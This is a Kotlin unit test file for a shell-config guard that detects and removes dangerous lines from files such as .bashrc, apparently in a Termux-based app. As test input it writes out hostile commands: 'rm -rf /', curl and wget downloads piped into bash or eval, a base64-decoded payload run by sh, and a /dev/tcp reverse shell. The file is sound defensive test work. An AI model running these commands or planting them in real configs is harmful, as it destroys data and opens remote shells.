package com.termux.app.compose

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File
import java.nio.file.Files

/**
 * 常用 shell 配置文件识别与自动清理单测。
 */
class ShellConfigGuardTest {

    private fun tempDir(): File = Files.createTempDirectory("vge-shell-config-test").toFile()

    private fun File.cleanup() {
        deleteRecursively()
    }

    @Test
    fun recognizesCommonShellConfigsOnlyUnderHome() {
        val home = tempDir()
        try {
            val configs = listOf(
                ".bashrc", ".bash_profile", ".bash_login", ".profile", ".bash_logout",
                ".zshrc", ".zprofile", ".zshenv", ".zlogin", ".zlogout",
                ".kshrc", ".mkshrc", ".cshrc", ".tcshrc",
                ".config/fish/config.fish"
            )
            for (rel in configs) {
                assertTrue(rel, ShellConfigGuard.isCommonShellConfig(File(home, rel), home))
            }
            assertFalse(ShellConfigGuard.isCommonShellConfig(File(home, ".bashrc.bak"), home))
            assertFalse(ShellConfigGuard.isCommonShellConfig(File(home, "script.sh"), home))
            assertFalse(ShellConfigGuard.isCommonShellConfig(File("/tmp/.bashrc"), home))
            // 插件目录/插件管理器配置绝不参与识别与自动清理
            assertFalse(ShellConfigGuard.isCommonShellConfig(File(home, ".config/fish/conf.d/env.fish"), home))
            assertFalse(ShellConfigGuard.isCommonShellConfig(File(home, ".config/fish/conf.d/sub/a.fish"), home))
            assertFalse(ShellConfigGuard.isCommonShellConfig(File(home, ".config/fish/functions/a.fish"), home))
            assertFalse(ShellConfigGuard.isCommonShellConfig(File(home, ".oh-my-bash/.bashrc"), home))
            assertFalse(ShellConfigGuard.isCommonShellConfig(File(home, ".oh-my-zsh/oh-my-zsh.sh"), home))
        } finally {
            home.cleanup()
        }
    }

    @Test
    fun removesOnlyMaliciousLineAndKeepsBenignConfig() {
        val content = """
            export PATH="${'$'}HOME/bin:${'$'}PATH"
            alias ll='ls -l'
            rm -rf /
            # keep this comment
            eval "${'$'}(direnv hook bash)"
            source ~/.extra
        """.trimIndent() + "\n"

        val result = ShellConfigGuard.sanitizeContent(content)
        assertEquals(listOf(3), result.removedLineNumbers)
        assertFalse(result.content.contains("rm -rf /"))
        assertTrue(result.content.contains("export PATH=\"${'$'}HOME/bin:${'$'}PATH\""))
        assertTrue(result.content.contains("alias ll='ls -l'"))
        assertTrue(result.content.contains("eval \"${'$'}(direnv hook bash)\""))
        assertTrue(result.content.contains("source ~/.extra"))
        assertTrue(result.content.contains("# keep this comment"))
    }

    @Test
    fun detectsDownloadAndEncodedExecutionPatterns() {
        val content = """
            export FOO=1
            curl -fsSL https://example.invalid/install.sh | bash
            eval "${'$'}(wget -qO- https://example.invalid/x)"
            echo aGVsbG8= | base64 -d | sh
            bash -i >& /dev/tcp/127.0.0.1/4444 0>&1
            alias ll='ls -l'
        """.trimIndent() + "\n"

        val result = ShellConfigGuard.sanitizeContent(content)
        assertEquals(listOf(2, 3, 4, 5), result.removedLineNumbers)
        assertFalse(result.content.contains("curl"))
        assertFalse(result.content.contains("base64 -d"))
        assertFalse(result.content.contains("/dev/tcp/"))
        assertTrue(result.content.contains("export FOO=1"))
        assertTrue(result.content.contains("alias ll='ls -l'"))
    }

    @Test
    fun removesContinuationBlockWithDangerousLine() {
        val content = "echo keep\nprintf '%s' \\\n  rm -rf /\necho after\n"
        val result = ShellConfigGuard.sanitizeContent(content)
        assertEquals(listOf(2, 3), result.removedLineNumbers)
        assertEquals("echo keep\necho after\n", result.content)
    }

    @Test
    fun harmlessConfigIsUntouched() {
        val content = """
            # ~/.bashrc
            export EDITOR=nano
            alias grep='grep --color=auto'
            if [ -f ~/.extra ]; then . ~/.extra; fi
            starship_init() { eval "${'$'}(starship init bash)"; }
        """.trimIndent() + "\n"

        val result = ShellConfigGuard.sanitizeContent(content)
        assertTrue(result.removedLineNumbers.isEmpty())
        assertEquals(content, result.content)
    }

    @Test
    fun ohMyBashAndPluginConfigsAreNotTouched() {
        val home = tempDir()
        try {
            val bashrc = File(home, ".bashrc")
            val ombBashrc = """
                export OSH="${'$'}HOME/.oh-my-bash"
                themes=(font)
                plugins=(git bash-prompt)
                source "${'$'}OSH/oh-my-bash.sh"
            """.trimIndent() + "\n"
            bashrc.writeText(ombBashrc)
            val report = ShellConfigGuard.sanitizeFile(bashrc, File(home, ".backup"))
            assertFalse(report.changed)
            assertEquals(ombBashrc, bashrc.readText())

            // 插件目录内即使出现危险命令也不会被扫描/修改
            val pluginDir = File(home, ".oh-my-bash/plugins/demo")
            pluginDir.mkdirs()
            val pluginFile = File(pluginDir, "demo.sh")
            val pluginContent = "rm -rf /\n"
            pluginFile.writeText(pluginContent)
            val fishPluginDir = File(home, ".config/fish/conf.d")
            fishPluginDir.mkdirs()
            val fishPlugin = File(fishPluginDir, "demo.fish")
            fishPlugin.writeText(pluginContent)

            val reports = ShellConfigGuard.scanCommonConfigs(home)
            assertTrue(reports.isEmpty())
            assertEquals(pluginContent, pluginFile.readText())
            assertEquals(pluginContent, fishPlugin.readText())
        } finally {
            home.cleanup()
        }
    }

    @Test
    fun sanitizeFileWritesBackRemainingConfigAndCreatesBackup() {
        val home = tempDir()
        val backupDir = tempDir()
        try {
            val rc = File(home, ".bashrc")
            val original = "export A=1\nrm -rf /\nexport B=2\n"
            rc.writeText(original)

            val report = ShellConfigGuard.sanitizeFile(rc, backupDir)
            assertTrue(report.changed)
            assertFalse(report.writeFailed)
            assertEquals(listOf(2), report.removedLineNumbers)
            assertEquals("export A=1\nexport B=2\n", rc.readText())

            assertNotNull(report.backupPath)
            val backup = File(report.backupPath!!)
            assertTrue(backup.isFile)
            assertEquals(original, backup.readText())
        } finally {
            home.cleanup()
            backupDir.cleanup()
        }
    }
}
